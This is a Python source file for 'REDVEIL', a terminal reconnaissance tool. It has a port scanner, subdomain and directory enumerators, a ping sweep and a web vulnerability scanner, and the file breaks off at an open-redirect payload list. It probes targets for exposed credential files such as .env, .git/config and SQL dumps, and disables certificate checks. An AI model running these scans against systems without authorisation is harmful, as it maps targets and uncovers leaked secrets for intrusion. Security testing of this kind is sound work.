#!/usr/bin/env python3

import os
import sys
import io
import socket
import subprocess
import json
import re
import random
import hashlib
import urllib.request
import urllib.parse
import urllib.error
import ssl
import shutil
import platform
import struct
import string
import base64
import binascii
import time
import threading
import math
import glob as globmod
import sqlite3
import itertools
from datetime import datetime

_CREATE_NO_WINDOW = 0x08000000

def _run(cmd, **kwargs):
    """subprocess.run wrapper — binary capture + CREATE_NO_WINDOW to fully isolate
    subprocesses from the console (prevents font/codepage changes)."""
    kwargs.setdefault("capture_output", True)
    kwargs.setdefault("timeout", 15)
    # Force binary mode — no text/encoding so _readerthread reads raw bytes.
    kwargs.pop("text", None)
    kwargs.pop("encoding", None)
    kwargs.pop("errors", None)
    # CREATE_NO_WINDOW prevents subprocesses from touching the console at all.
    if os.name == "nt":
        kwargs.setdefault("creationflags", _CREATE_NO_WINDOW)
    result = subprocess.run(cmd, **kwargs)
    # Decode bytes → str manually
    if isinstance(result.stdout, bytes):
        result.stdout = result.stdout.decode("utf-8", errors="replace")
    if isinstance(result.stderr, bytes):
        result.stderr = result.stderr.decode("utf-8", errors="replace")
    return result


class C:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"


def term_width():
    return shutil.get_terminal_size((80, 24)).columns


def _clean_domain(raw):
    """Strip protocol, path, port from user input to get a bare domain/IP."""
    raw = raw.strip()
    raw = re.sub(r'^https?://', '', raw)
    raw = raw.split('/')[0]   # remove path
    raw = raw.split(':')[0]   # remove port
    return raw.strip()


def center(text):
    w = term_width()
    lines = text.split("\n")
    return "\n".join(line.center(w) if line.strip() else line for line in lines)


def banner():
    R = C.RED
    DR = "\033[31m"
    B = C.BOLD
    D = C.DIM
    X = C.RESET
    inner = 60
    border = f"{R}{B}"
    raw_content = [
        "  ██████╗ ███████╗██████╗ ██╗   ██╗███████╗██╗██╗",
        "  ██╔══██╗██╔════╝██╔══██╗██║   ██║██╔════╝██║██║",
        "  ██████╔╝█████╗  ██║  ██║██║   ██║█████╗  ██║██║",
        "  ██╔══██╗██╔══╝  ██║  ██║╚██╗ ██╔╝██╔══╝  ██║██║",
        "  ██║  ██║███████╗██████╔╝ ╚████╔╝ ███████╗██║██████╗",
        "  ╚═╝  ╚═╝╚══════╝╚═════╝   ╚═══╝  ╚══════╝╚═╝╚═════╝",
    ]
    raw = []
    raw.append(f"{border}╔{'═' * inner}╗{X}")
    for line in raw_content:
        padded = line + " " * (inner - len(line))
        raw.append(f"{border}║{X}{R}{padded}{border}║{X}")
    subtitle = "REDVEIL  v1.0  -  OPSEC & RECON"
    sub_pad = (inner - len(subtitle)) // 2
    raw.append(f"{border}║{X}{R}{' ' * sub_pad}{subtitle}{' ' * (inner - sub_pad - len(subtitle))}{border}║{X}")
    raw.append(f"{border}╠{'═' * inner}╣{X}")
    disclaimer = "  For authorized and educational use only"
    raw.append(f"{border}║{X}{DR}{disclaimer}{' ' * (inner - len(disclaimer))}{border}║{X}")
    raw.append(f"{border}╚{'═' * inner}╝{X}")
    w = term_width()
    box_w = inner + 2
    print()
    for line in raw:
        pad = max((w - box_w) // 2, 0)
        print(" " * pad + line)
    print()


def clear():
    # Use ANSI escape codes instead of os.system("cls") to avoid spawning
    # cmd.exe which can change the console codepage/font on Windows.
    sys.stdout.write("\033[2J\033[H")
    sys.stdout.flush()


def get_key():
    if os.name == "nt":
        import msvcrt
        key = msvcrt.getch()
        if key in (b"\x00", b"\xe0"):
            key2 = msvcrt.getch()
            if key2 == b"H":
                return "up"
            elif key2 == b"P":
                return "down"
            elif key2 == b"I":
                return "pgup"
            elif key2 == b"Q":
                return "pgdn"
            return None
        if key in (b"\r", b"\n", b"\x1b", b"q", b"Q"):
            return "quit"
        return None
    else:
        import tty
        import termios
        fd = sys.stdin.fileno()
        old = termios.tcgetattr(fd)
        try:
            tty.setraw(fd)
            key = sys.stdin.read(1)
            if key == "\x1b":
                seq = sys.stdin.read(2)
                if seq == "[A":
                    return "up"
                elif seq == "[B":
                    return "down"
                elif seq == "[5":
                    sys.stdin.read(1)
                    return "pgup"
                elif seq == "[6":
                    sys.stdin.read(1)
                    return "pgdn"
                return "quit"
            if key in ("\r", "\n", "q", "Q"):
                return "quit"
        finally:
            termios.tcsetattr(fd, termios.TCSADRAIN, old)
        return None


def pager(lines, title=""):
    th = shutil.get_terminal_size((80, 24)).lines
    tw = term_width()
    visible = th - 4
    offset = 0
    max_offset = max(0, len(lines) - visible)

    while True:
        clear()
        w = 50
        pad = max((tw - w) // 2, 0)
        prefix = " " * pad
        print(f"{prefix}{C.RED}{'=' * w}")
        print(f"{prefix}  {C.RED}{C.BOLD}{title}{C.RESET}")
        print(f"{prefix}{C.RED}{'=' * w}{C.RESET}\n")

        end = min(offset + visible, len(lines))
        for i in range(offset, end):
            print(lines[i])

        indicator = f"[{offset + 1}-{end}/{len(lines)}]"
        nav = "Arrow Up/Down | PgUp/PgDn | ENTER/Q to exit"
        print(f"\n{C.DIM}  {indicator}  {nav}{C.RESET}", end="", flush=True)

        key = get_key()
        if key == "quit":
            return
        elif key == "up" and offset > 0:
            offset -= 1
        elif key == "down" and offset < max_offset:
            offset += 1
        elif key == "pgup":
            offset = max(0, offset - visible)
        elif key == "pgdn":
            offset = min(max_offset, offset + visible)


def run_with_pager(func, title):
    old_stdout = sys.stdout
    buf = io.StringIO()

    class Tee:
        def __getattr__(self, name):
            return getattr(old_stdout, name)
        def write(self, text):
            old_stdout.write(text)
            buf.write(text)
        def flush(self):
            old_stdout.flush()

    sys.stdout = Tee()
    try:
        func()
    finally:
        sys.stdout = old_stdout

    raw = buf.getvalue()
    lines = raw.split("\n")
    # Strip the header/banner lines produced by header() inside the function —
    # the pager draws its own title bar so we skip until the actual content.
    start = 0
    eq_count = 0
    for i, line in enumerate(lines):
        stripped = re.sub(r'\033\[[0-9;]*m', '', line).strip()
        if stripped and all(c == '=' for c in stripped) and len(stripped) >= 20:
            eq_count += 1
            if eq_count >= 2:
                start = i + 1
                break
    while start < len(lines) and not lines[start].strip():
        start += 1
    content = lines[start:]

    th = shutil.get_terminal_size((80, 24)).lines
    if len(content) > th - 6:
        # Content is long — clear screen and show in scrollable pager.
        pager(content, title)
    else:
        # Short output already visible on screen — just pause.
        pause()


def pause():
    input(f"\n{C.DIM}[Press ENTER to continue...]{C.RESET}")


def header(title):
    clear()
    banner()
    w = 50
    tw = term_width()
    pad = max((tw - w) // 2, 0)
    prefix = " " * pad
    print(f"{prefix}{C.RED}{'=' * w}")
    print(f"{prefix}  {C.RED}{C.BOLD}{title}{C.RESET}")
    print(f"{prefix}{C.RED}{'=' * w}{C.RESET}\n")


def port_scan():
    header("PORT SCANNER")
    target = _clean_domain(input(f"{C.GREEN}[+] Target (IP/domain): {C.RESET}"))
    if not target:
        return

    port_range = input(f"{C.GREEN}[+] Port range (e.g. 1-1024) [{C.YELLOW}1-1024{C.GREEN}]: {C.RESET}").strip()
    if not port_range:
        port_range = "1-1024"

    try:
        start_port, end_port = map(int, port_range.split("-"))
    except ValueError:
        print(f"{C.RED}[-] Invalid port range.{C.RESET}")
        return

    try:
        target_ip = socket.gethostbyname(target)
    except socket.gaierror:
        print(f"{C.RED}[-] Cannot resolve: {target}{C.RESET}")
        return

    print(f"\n{C.YELLOW}[*] Scanning {target_ip} ({target}) ports {start_port}-{end_port}...{C.RESET}\n")

    open_ports = []
    for port in range(start_port, end_port + 1):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target_ip, port))
            if result == 0:
                try:
                    service = socket.getservbyport(port)
                except OSError:
                    service = "unknown"
                print(f"  {C.GREEN}[OPEN]{C.RESET} Port {C.BOLD}{port}{C.RESET}/{service}")
                open_ports.append((port, service))
            sock.close()
        except (socket.timeout, OSError):
            pass

    print(f"\n{C.CYAN}[*] Found {len(open_ports)} open ports.{C.RESET}")


def whois_lookup():
    header("WHOIS LOOKUP")
    domain = _clean_domain(input(f"{C.GREEN}[+] Domain: {C.RESET}"))
    if not domain:
        return

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.connect(("whois.iana.org", 43))
        sock.send((domain + "\r\n").encode())
        response = b""
        while True:
            data = sock.recv(4096)
            if not data:
                break
            response += data
        sock.close()

        result = response.decode("utf-8", errors="ignore")
        print(f"\n{C.WHITE}{result}{C.RESET}")

        refer_match = re.search(r"refer:\s+(\S+)", result)
        if refer_match:
            whois_server = refer_match.group(1)
            print(f"{C.YELLOW}[*] Redirecting to {whois_server}...{C.RESET}\n")
            sock2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock2.settimeout(10)
            sock2.connect((whois_server, 43))
            sock2.send((domain + "\r\n").encode())
            response2 = b""
            while True:
                data = sock2.recv(4096)
                if not data:
                    break
                response2 += data
            sock2.close()
            print(f"{C.WHITE}{response2.decode('utf-8', errors='ignore')}{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[-] WHOIS error: {e}{C.RESET}")


def dns_lookup():
    header("DNS LOOKUP")
    domain = _clean_domain(input(f"{C.GREEN}[+] Domain: {C.RESET}"))
    if not domain:
        return

    print(f"\n{C.YELLOW}[*] Fetching DNS records for {domain}...{C.RESET}\n")

    try:
        ips = socket.getaddrinfo(domain, None)
        seen = set()
        for info in ips:
            ip = info[4][0]
            family = "IPv4" if info[0] == socket.AF_INET else "IPv6"
            if ip not in seen:
                print(f"  {C.GREEN}[{family}]{C.RESET} {ip}")
                seen.add(ip)
    except socket.gaierror as e:
        print(f"{C.RED}[-] Cannot resolve: {e}{C.RESET}")
        return

    for rtype in ["MX", "NS", "TXT"]:
        try:
            cmd = ["nslookup", f"-type={rtype}", domain]
            result = _run(cmd, capture_output=True, text=True, timeout=10)
            if result.stdout:
                lines = [l for l in result.stdout.split("\n") if domain in l or "mail" in l.lower() or "nameserver" in l.lower() or "text" in l.lower()]
                if lines:
                    print(f"\n  {C.CYAN}[{rtype}]{C.RESET}")
                    for line in lines:
                        print(f"    {line.strip()}")
        except (FileNotFoundError, subprocess.TimeoutExpired):
            pass


def subdomain_enum():
    header("SUBDOMAIN ENUMERATION")
    domain = _clean_domain(input(f"{C.GREEN}[+] Base domain: {C.RESET}"))
    if not domain:
        return

    common_subs = [
        "www", "mail", "ftp", "smtp", "pop", "imap", "webmail", "admin",
        "portal", "vpn", "ns1", "ns2", "dns", "api", "dev", "staging",
        "test", "beta", "shop", "store", "blog", "forum", "wiki", "git",
        "gitlab", "github", "jenkins", "ci", "cd", "monitor", "grafana",
        "kibana", "elastic", "db", "database", "mysql", "postgres", "redis",
        "cache", "cdn", "static", "assets", "media", "images", "img",
        "upload", "download", "backup", "old", "new", "m", "mobile",
        "app", "sso", "auth", "login", "register", "status", "health",
        "docs", "doc", "support", "help", "ticket", "jira", "confluence",
        "slack", "teams", "chat", "remote", "rdp", "ssh", "proxy",
        "gateway", "firewall", "dmz", "internal", "intranet", "extranet",
        "cloud", "aws", "azure", "gcp", "s3", "storage", "file",
    ]

    custom = input(f"{C.GREEN}[+] Additional subdomains (comma-separated, or ENTER): {C.RESET}").strip()
    if custom:
        common_subs.extend([s.strip() for s in custom.split(",")])

    print(f"\n{C.YELLOW}[*] Checking {len(common_subs)} subdomains for {domain}...{C.RESET}\n")

    found = []
    for sub in common_subs:
        full = f"{sub}.{domain}"
        try:
            ip = socket.gethostbyname(full)
            print(f"  {C.GREEN}[FOUND]{C.RESET} {full} -> {ip}")
            found.append((full, ip))
        except socket.gaierror:
            pass

    print(f"\n{C.CYAN}[*] Found {len(found)} subdomains.{C.RESET}")


def banner_grab():
    header("BANNER GRABBING")
    target = _clean_domain(input(f"{C.GREEN}[+] Target (IP/domain): {C.RESET}"))
    port = input(f"{C.GREEN}[+] Port [{C.YELLOW}80{C.GREEN}]: {C.RESET}").strip()
    port = int(port) if port else 80

    try:
        target_ip = socket.gethostbyname(target)
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((target_ip, port))

        if port in (80, 8080, 8443, 443):
            sock.send(f"HEAD / HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n".encode())
        else:
            sock.send(b"\r\n")

        response = sock.recv(4096)
        sock.close()

        print(f"\n{C.WHITE}{response.decode('utf-8', errors='ignore')}{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def dir_scan():
    header("DIRECTORY / PATH SCANNER")
    base_url = input(f"{C.GREEN}[+] Target URL (e.g. https://example.com): {C.RESET}").strip()
    if not base_url:
        return
    if not base_url.startswith("http"):
        base_url = "https://" + base_url
    base_url = base_url.rstrip("/")

    common_paths = [
        "", "index", "index.html", "index.php",
        "about", "about-us", "contact", "contact-us",
        "login", "signin", "sign-in", "register", "signup", "sign-up",
        "admin", "administrator", "dashboard", "panel", "cpanel",
        "wp-admin", "wp-login.php", "wp-content", "wp-includes",
        "api", "api/v1", "api/v2", "graphql",
        "robots.txt", "sitemap.xml", "sitemap_index.xml", ".well-known",
        "favicon.ico", "humans.txt", "security.txt", ".well-known/security.txt",
        "privacy", "privacy-policy", "polityka-prywatnosci",
        "terms", "terms-of-service", "regulamin", "tos",
        "cookie", "cookie-policy", "cookies", "rodo", "gdpr",
        "faq", "help", "support",
        "blog", "news", "articles", "posts",
        "shop", "store", "products", "cart", "checkout",
        "search", "404", "error",
        "assets", "static", "css", "js", "images", "img", "media", "uploads",
        "files", "documents", "docs", "download", "downloads",
        "fonts", "vendor", "lib",
        ".git", ".git/config", ".env", ".htaccess", "web.config",
        "backup", "db", "database", "sql", "dump",
        "test", "dev", "staging", "debug",
        "server-status", "server-info", "info.php", "phpinfo.php",
        "config", "configuration", "settings", "setup", "install",
        "cgi-bin", "scripts", "includes",
        "feed", "rss", "atom",
        "profile", "account", "user", "users", "members",
        "gallery", "portfolio", "services", "pricing",
        "newsletter", "subscribe", "unsubscribe",
        "redirect", "logout", "signout",
    ]

    custom = input(f"{C.GREEN}[+] Additional paths (comma-separated, or ENTER): {C.RESET}").strip()
    if custom:
        common_paths.extend([p.strip().strip("/") for p in custom.split(",")])

    print(f"\n{C.YELLOW}[*] Scanning {len(common_paths)} paths on {base_url}...{C.RESET}\n")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    found = []
    for path in common_paths:
        url = f"{base_url}/{path}" if path else base_url
        try:
            req = urllib.request.Request(url, method="HEAD")
            req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
            resp = urllib.request.urlopen(req, timeout=5, context=ctx)
            code = resp.status
            if code < 400:
                size = resp.headers.get("Content-Length", "?")
                print(f"  {C.GREEN}[{code}]{C.RESET} /{path}  ({size} bytes)")
                found.append((path, code))
        except urllib.error.HTTPError as e:
            if e.code == 403:
                print(f"  {C.YELLOW}[403]{C.RESET} /{path}  (Forbidden)")
                found.append((path, 403))
        except Exception:
            pass

    print(f"\n{C.CYAN}[*] Found {len(found)} accessible paths.{C.RESET}")


def http_headers():
    header("HTTP HEADERS ANALYSIS")
    url = input(f"{C.GREEN}[+] URL (e.g. https://example.com): {C.RESET}").strip()
    if not url:
        return
    if not url.startswith("http"):
        url = "https://" + url

    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

        req = urllib.request.Request(url, method="HEAD")
        req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)

        print(f"\n  {C.GREEN}Status:{C.RESET} {resp.status}")
        print(f"\n  {C.CYAN}Response Headers:{C.RESET}")
        for key, val in resp.headers.items():
            print(f"    {C.YELLOW}{key}:{C.RESET} {val}")

        security_headers = {
            "Strict-Transport-Security": "HSTS",
            "Content-Security-Policy": "CSP",
            "X-Content-Type-Options": "X-Content-Type-Options",
            "X-Frame-Options": "X-Frame-Options",
            "X-XSS-Protection": "XSS Protection",
            "Referrer-Policy": "Referrer Policy",
            "Permissions-Policy": "Permissions Policy",
        }

        print(f"\n  {C.CYAN}Security Headers Analysis:{C.RESET}")
        for hdr, name in security_headers.items():
            if resp.headers.get(hdr):
                print(f"    {C.GREEN}[+]{C.RESET} {name}: {resp.headers[hdr]}")
            else:
                print(f"    {C.RED}[-]{C.RESET} {name}: MISSING")

    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def reverse_dns():
    header("REVERSE DNS LOOKUP")
    ip = _clean_domain(input(f"{C.GREEN}[+] IP address: {C.RESET}"))
    if not ip:
        return

    try:
        hostname, aliases, addresses = socket.gethostbyaddr(ip)
        print(f"\n  {C.GREEN}Hostname:{C.RESET} {hostname}")
        if aliases:
            print(f"  {C.GREEN}Aliases:{C.RESET} {', '.join(aliases)}")
        print(f"  {C.GREEN}Addresses:{C.RESET} {', '.join(addresses)}")
    except socket.herror:
        print(f"{C.RED}[-] No PTR record found for {ip}{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def network_scan():
    header("NETWORK SCANNER (PING SWEEP)")
    subnet = input(f"{C.GREEN}[+] Subnet (e.g. 192.168.1.0/24): {C.RESET}").strip()
    if not subnet:
        return

    print(f"\n{C.YELLOW}[*] Scanning network {subnet}...{C.RESET}\n")

    try:
        base_ip = subnet.rsplit(".", 1)[0]
        alive_hosts = []

        for i in range(1, 255):
            ip = f"{base_ip}.{i}"
            if os.name == "nt":
                cmd = ["ping", "-n", "1", "-w", "500", ip]
            else:
                cmd = ["ping", "-c", "1", "-W", "1", ip]

            result = _run(cmd, capture_output=True, text=True, timeout=3)
            if result.returncode == 0:
                try:
                    hostname = socket.gethostbyaddr(ip)[0]
                except (socket.herror, socket.gaierror):
                    hostname = "N/A"
                print(f"  {C.GREEN}[ALIVE]{C.RESET} {ip} ({hostname})")
                alive_hosts.append(ip)

        print(f"\n{C.CYAN}[*] Found {len(alive_hosts)} alive hosts.{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def tcp_port_check():
    header("TCP PORT CHECK")
    target = _clean_domain(input(f"{C.GREEN}[+] Target (IP/domain): {C.RESET}"))
    ports_input = input(f"{C.GREEN}[+] Ports (comma-separated) [{C.YELLOW}21,22,23,25,53,80,110,143,443,445,993,995,3306,3389,5432,8080{C.GREEN}]: {C.RESET}").strip()

    if not target:
        return

    if not ports_input:
        ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 993, 995, 3306, 3389, 5432, 8080]
    else:
        ports = [int(p.strip()) for p in ports_input.split(",")]

    try:
        target_ip = socket.gethostbyname(target)
    except socket.gaierror:
        print(f"{C.RED}[-] Cannot resolve: {target}{C.RESET}")
        return

    print(f"\n{C.YELLOW}[*] Checking ports on {target_ip}...{C.RESET}\n")

    for port in ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((target_ip, port))
            try:
                service = socket.getservbyport(port)
            except OSError:
                service = "unknown"
            if result == 0:
                print(f"  {C.GREEN}[OPEN]  {C.RESET} {port}/tcp  {service}")
            else:
                print(f"  {C.RED}[CLOSED]{C.RESET} {port}/tcp  {service}")
            sock.close()
        except (socket.timeout, OSError):
            print(f"  {C.YELLOW}[FILTER]{C.RESET} {port}/tcp")


def traceroute():
    header("TRACEROUTE")
    target = _clean_domain(input(f"{C.GREEN}[+] Target (IP/domain): {C.RESET}"))
    if not target:
        return

    print(f"\n{C.YELLOW}[*] Traceroute to {target}...{C.RESET}\n")

    try:
        if os.name == "nt":
            cmd = ["tracert", "-d", target]
        else:
            cmd = ["traceroute", "-n", target]

        popen_flags = _CREATE_NO_WINDOW if os.name == "nt" else 0
        process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                     creationflags=popen_flags)
        for raw_line in process.stdout:
            print(f"  {C.WHITE}{raw_line.decode('utf-8', errors='replace').rstrip()}{C.RESET}")
        process.wait()
    except FileNotFoundError:
        print(f"{C.RED}[-] traceroute/tracert not found.{C.RESET}")
    except Exception as e:
        print(f"{C.RED}[-] Error: {e}{C.RESET}")


def vuln_scan():
    header("WEB VULNERABILITY SCANNER")
    base_url = input(f"{C.GREEN}[+] Target URL (e.g. https://example.com): {C.RESET}").strip()
    if not base_url:
        return
    if not base_url.startswith("http"):
        base_url = "https://" + base_url
    base_url = base_url.rstrip("/")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    findings = []
    total_checks = 0

    def fetch(url, method="GET", headers_only=False):
        try:
            req = urllib.request.Request(url, method="HEAD" if headers_only else method)
            req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
            resp = urllib.request.urlopen(req, timeout=10, context=ctx)
            body = "" if headers_only else resp.read().decode("utf-8", errors="ignore")
            return resp, body
        except urllib.error.HTTPError as e:
            return e, ""
        except Exception:
            return None, ""

    section_count = 0

    def finding(severity, category, detail):
        nonlocal section_count
        findings.append((severity, category, detail))
        section_count += 1
        colors = {"CRITICAL": C.RED + C.BOLD, "HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.CYAN, "INFO": C.DIM}
        color = colors.get(severity, C.WHITE)
        print(f"  {color}[{severity}]{C.RESET} {category}: {detail}")

    def section_end():
        nonlocal section_count
        if section_count == 0:
            print(f"  {C.GREEN}[OK] No issues found{C.RESET}")
        else:
            sev_list = [f[0] for f in findings[-section_count:]]
            worst = "INFO"
            for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
                if s in sev_list:
                    worst = s
                    break
            colors = {"CRITICAL": C.RED + C.BOLD, "HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.CYAN, "INFO": C.DIM}
            print(f"  {colors[worst]}--- {section_count} issue(s) found{C.RESET}")
        section_count = 0

    print(f"\n{C.YELLOW}[*] Scanning {base_url}...{C.RESET}\n")

    print(f"{C.CYAN}[1/7] Security Headers...{C.RESET}")
    resp, _ = fetch(base_url, headers_only=True)
    if resp and hasattr(resp, "headers"):
        hdrs = resp.headers

        security_headers = {
            "Strict-Transport-Security": ("HSTS missing - vulnerable to SSL stripping attacks (MITM)", "HIGH"),
            "Content-Security-Policy": ("CSP missing - vulnerable to XSS and data injection attacks", "HIGH"),
            "X-Content-Type-Options": ("X-Content-Type-Options missing - vulnerable to MIME sniffing", "MEDIUM"),
            "X-Frame-Options": ("X-Frame-Options missing - vulnerable to clickjacking attacks", "MEDIUM"),
            "Referrer-Policy": ("Referrer-Policy missing - may leak sensitive URLs to third parties", "LOW"),
            "Permissions-Policy": ("Permissions-Policy missing - browser features not restricted", "LOW"),
            "X-XSS-Protection": ("X-XSS-Protection missing - legacy XSS filter not enabled", "LOW"),
            "Cross-Origin-Opener-Policy": ("COOP missing - vulnerable to cross-origin attacks", "LOW"),
            "Cross-Origin-Resource-Policy": ("CORP missing - resources can be loaded cross-origin", "LOW"),
        }

        for hdr, (msg, sev) in security_headers.items():
            total_checks += 1
            if not hdrs.get(hdr):
                finding(sev, "Missing Header", msg)

        total_checks += 1
        server = hdrs.get("Server", "")
        if server:
            finding("MEDIUM", "Server Disclosure", f"Server header exposes: {server}")
        total_checks += 1
        powered = hdrs.get("X-Powered-By", "")
        if powered:
            finding("MEDIUM", "Tech Disclosure", f"X-Powered-By exposes: {powered}")
        total_checks += 1
        aspnet = hdrs.get("X-AspNet-Version", "")
        if aspnet:
            finding("MEDIUM", "Tech Disclosure", f"X-AspNet-Version exposes: {aspnet}")

        total_checks += 1
        if base_url.startswith("https"):
            hsts = hdrs.get("Strict-Transport-Security", "")
            if hsts:
                if "includeSubDomains" not in hsts:
                    finding("LOW", "HSTS Config", "HSTS does not include subdomains")
                if "preload" not in hsts:
                    finding("INFO", "HSTS Config", "HSTS preload not enabled")
                max_age_match = re.search(r"max-age=(\d+)", hsts)
                if max_age_match and int(max_age_match.group(1)) < 31536000:
                    finding("LOW", "HSTS Config", f"HSTS max-age too short: {max_age_match.group(1)}s (should be >= 31536000)")

        total_checks += 1
        cache = hdrs.get("Cache-Control", "")
        if not cache or ("no-store" not in cache and "private" not in cache):
            finding("LOW", "Caching", "No strict Cache-Control - sensitive pages may be cached")

    section_end()

    print(f"\n{C.CYAN}[2/7] Cookie Security...{C.RESET}")
    resp2, _ = fetch(base_url, headers_only=True)
    if resp2 and hasattr(resp2, "headers"):
        cookies_raw = resp2.headers.get_all("Set-Cookie") or []
        for cookie in cookies_raw:
            total_checks += 1
            cookie_name = cookie.split("=")[0].strip()
            issues = []
            if "Secure" not in cookie:
                issues.append("missing Secure flag")
            if "HttpOnly" not in cookie:
                issues.append("missing HttpOnly flag")
            if "SameSite" not in cookie:
                issues.append("missing SameSite attribute")
            if issues:
                finding("HIGH", "Cookie", f"'{cookie_name}' - {', '.join(issues)}")

    section_end()

    print(f"\n{C.CYAN}[3/7] SSL/TLS Check...{C.RESET}")
    if base_url.startswith("https"):
        try:
            parsed = urllib.parse.urlparse(base_url)
            hostname = parsed.hostname
            port = parsed.port or 443
            context = ssl.create_default_context()
            with socket.create_connection((hostname, port), timeout=10) as sock:
                with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert()
                    protocol = ssock.version()

                    total_checks += 1
                    if protocol in ("TLSv1", "TLSv1.1"):
                        finding("HIGH", "SSL/TLS", f"Outdated protocol: {protocol} (vulnerable to POODLE/BEAST)")
                    elif protocol == "TLSv1.2":
                        finding("INFO", "SSL/TLS", f"Using {protocol} (TLSv1.3 recommended)")

                    total_checks += 1
                    not_after = cert.get("notAfter", "")
                    if not_after:
                        from email.utils import parsedate_to_datetime
                        expiry = parsedate_to_datetime(not_after)
                        days_left = (expiry - datetime.now(expiry.tzinfo)).days
                        if days_left < 0:
                            finding("CRITICAL", "SSL/TLS", f"Certificate EXPIRED {abs(days_left)} days ago!")
                        elif days_left < 30:
                            finding("HIGH", "SSL/TLS", f"Certificate expires in {days_left} days")
                        elif days_left < 90:
                            finding("MEDIUM", "SSL/TLS", f"Certificate expires in {days_left} days")

                    total_checks += 1
                    san = []
                    for type_, value in cert.get("subjectAltName", []):
                        san.append(value)
                    if not san:
                        finding("MEDIUM", "SSL/TLS", "No Subject Alternative Names in certificate")

        except ssl.SSLCertVerificationError as e:
            finding("CRITICAL", "SSL/TLS", f"Certificate verification failed: {e}")
        except Exception as e:
            finding("MEDIUM", "SSL/TLS", f"SSL check error: {e}")
    else:
        total_checks += 1
        finding("CRITICAL", "SSL/TLS", "Site uses HTTP (no encryption) - all traffic is plaintext")

    section_end()

    print(f"\n{C.CYAN}[4/7] Sensitive Files & Leaks...{C.RESET}")
    sensitive_paths = [
        (".env", "CRITICAL", "Environment file exposed - may contain passwords/API keys"),
        (".git/config", "CRITICAL", "Git repository exposed - source code leak"),
        (".git/HEAD", "CRITICAL", "Git HEAD exposed - source code leak"),
        (".svn/entries", "HIGH", "SVN repository exposed"),
        (".DS_Store", "MEDIUM", "macOS directory listing exposed"),
        ("wp-config.php.bak", "CRITICAL", "WordPress config backup - database credentials"),
        ("backup.sql", "CRITICAL", "SQL backup file exposed"),
        ("dump.sql", "CRITICAL", "SQL dump file exposed"),
        ("database.sql", "CRITICAL", "Database file exposed"),
        ("phpinfo.php", "HIGH", "PHP info page exposed - full server config visible"),
        ("info.php", "HIGH", "PHP info page exposed"),
        ("server-status", "MEDIUM", "Apache server-status exposed"),
        ("server-info", "MEDIUM", "Apache server-info exposed"),
        ("elmah.axd", "HIGH", "ELMAH error log exposed (.NET)"),
        ("web.config", "HIGH", "IIS config file exposed"),
        ("crossdomain.xml", "LOW", "Flash crossdomain policy found"),
        ("clientaccesspolicy.xml", "LOW", "Silverlight access policy found"),
        (".htaccess", "HIGH", "Apache config file exposed"),
        ("debug", "MEDIUM", "Debug endpoint exposed"),
        ("trace.axd", "HIGH", "ASP.NET trace exposed"),
        ("readme.html", "LOW", "Readme file may reveal CMS version"),
        ("license.txt", "INFO", "License file may reveal CMS version"),
        ("CHANGELOG.md", "LOW", "Changelog may reveal version info"),
        ("admin", "INFO", "Admin panel found"),
        ("wp-login.php", "INFO", "WordPress login page found"),
    ]

    for path, severity, desc in sensitive_paths:
        total_checks += 1
        url = f"{base_url}/{path}"
        try:
            req = urllib.request.Request(url, method="HEAD")
            req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
            resp = urllib.request.urlopen(req, timeout=5, context=ctx)
            if resp.status < 400:
                finding(severity, "Sensitive File", f"/{path} - {desc}")
        except Exception:
            pass

    section_end()

    print(f"\n{C.CYAN}[5/7] HTTP Methods...{C.RESET}")
    sys.stdout.flush()
    try:
        dangerous_methods = ["PUT", "DELETE", "TRACE", "OPTIONS"]
        for method in dangerous_methods:
            total_checks += 1
            try:
                req = urllib.request.Request(base_url, method=method)
                req.add_header("User-Agent", "Mozilla/5.0")
                resp = urllib.request.urlopen(req, timeout=5, context=ctx)
                if resp.status < 400:
                    if method == "TRACE":
                        finding("HIGH", "HTTP Method", f"{method} enabled - vulnerable to Cross-Site Tracing (XST)")
                    elif method in ("PUT", "DELETE"):
                        finding("HIGH", "HTTP Method", f"{method} enabled - file upload/deletion possible")
                    else:
                        finding("INFO", "HTTP Method", f"{method} enabled")
            except Exception:
                pass
    except Exception:
        pass

    section_end()

    print(f"\n{C.CYAN}[6/7] Open Redirect...{C.RESET}")
    sys.stdout.flush()
    try:
        redirect_payloads = [
